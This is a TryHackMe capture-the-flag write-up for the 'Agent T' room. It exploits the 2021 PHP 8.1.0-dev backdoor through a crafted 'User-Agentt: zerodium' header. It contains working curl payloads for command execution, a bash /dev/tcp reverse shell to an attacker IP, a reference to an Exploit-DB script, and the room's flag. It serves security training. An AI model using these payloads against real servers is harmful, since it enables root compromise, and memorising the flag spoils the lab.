# TryHackMe — Agent T Writeup

## Room Overview

**Agent T** is a beginner-friendly boot-to-root room on TryHackMe. The target is a Linux host running a web service on port 80. The goal is to obtain the flag by exploiting a backdoor in a specific PHP development version.

---

## Reconnaissance

### Nmap Scan

```bash
nmap -sCV 10.114.153.12
```

**Results:**

```
PORT   STATE SERVICE VERSION
80/tcp open  http    PHP cli server 5.5 or later (PHP 8.1.0-dev)
|_http-title:  Admin Dashboard
```

Only port 80 is open. The critical finding is the service banner: **PHP 8.1.0-dev**.

### Why PHP 8.1.0-dev Matters

PHP 8.1.0-dev was a development build that, on March 28, 2021, was compromised — attackers pushed two malicious commits to the `php-src` repository. The backdoor was discovered and reverted within hours, but any server still running this build is vulnerable.

The backdoor works as follows:
- PHP checks for an HTTP request header named **`User-Agentt`** (note the double `t`).
- If the header value begins with the string **`zerodium`**, the remainder of the value is executed as PHP code via `zend_eval_string()`.

---

## Exploitation

### Step 1 — Verify the Backdoor

Confirm the header is present and the version is vulnerable:

```bash
curl -I http://10.114.153.12
```

Look for `X-Powered-By: PHP/8.1.0-dev`.

### Step 2 — Test Command Execution

Send a crafted request with the `User-Agentt` header:

```bash
curl -H "User-Agentt: zerodiumsystem('id');" http://10.114.153.12
```

If the backdoor is active, the response body will contain the output of `id`, typically:

```
uid=0(root) gid=0(root) groups=0(root)
```

This confirms both code execution and that the web server is running as **root**.

### Step 3 — Obtain a Reverse Shell

Start a listener on the attacker machine (Kali at `192.168.198.30`):

```bash
nc -lvnp 4444
```

In a second terminal, trigger a reverse shell through the backdoor:

```bash
curl -H "User-Agentt: zerodiumsystem('bash -c \"bash -i >& /dev/tcp/192.168.198.30/4444 0>&1\"');" http://10.114.153.12
```

The listener receives a connection and drops into a root shell.

### Alternative — Exploit-DB Script

A public exploit script (EDB-ID 49933) automates the process:

```bash
searchsploit -m 49933
python3 49933.py
```

Enter `http://10.114.153.12` when prompted to obtain an interactive pseudo-shell.

---

## Post-Exploitation
<img width="712" height="560" alt="image" src="https://github.com/user-attachments/assets/9c01594a-e5da-4ca3-a778-29e4a3ec0253" />

### Step 4 — Locate and Read the Flag

```bash
ls /
cat /flag.txt
```

The flag is located at the filesystem root:

```
flag{4127d0530abf16d6d23973e3df8dbecb}
```

No privilege escalation is required — the backdoor yields a root shell directly.

---

## Summary

| Phase | Action |
|-------|--------|
| Recon | `nmap -sCV` revealed port 80 running PHP 8.1.0-dev |
| Vulnerability | PHP 8.1.0-dev backdoor via `User-Agentt: zerodium...` header |
| Exploitation | `curl` with crafted header, or EDB-ID 49933 script |
| Shell | Reverse shell to `192.168.198.30:4444` as root |
| Flag | `/flag.txt` → `flag{4127d0530abf16d6d23973e3df8dbecb}` |

---

## Key Takeaways

- **Version banners matter.** The `PHP 8.1.0-dev` string in the nmap output was the entire vulnerability — no directory brute-forcing or web app analysis was needed.
- **The backdoor is header-based.** The trigger is the `User-Agentt` header (double `t`) with a value starting with `zerodium`, followed by PHP code.
- **The shell is already root.** This room is a pure "exploit the known CVE/backdoor" exercise, not a privilege escalation challenge.
- **Automation exists.** Exploit-DB 49933 handles the request crafting and gives an interactive shell.

---

## References

- Exploit-DB: [PHP 8.1.0-dev Backdoor — EDB-ID 49933](https://www.exploit-db.com/exploits/49933)
- PHP source repository incident (March 2021): malicious commits reverted from `php-src`
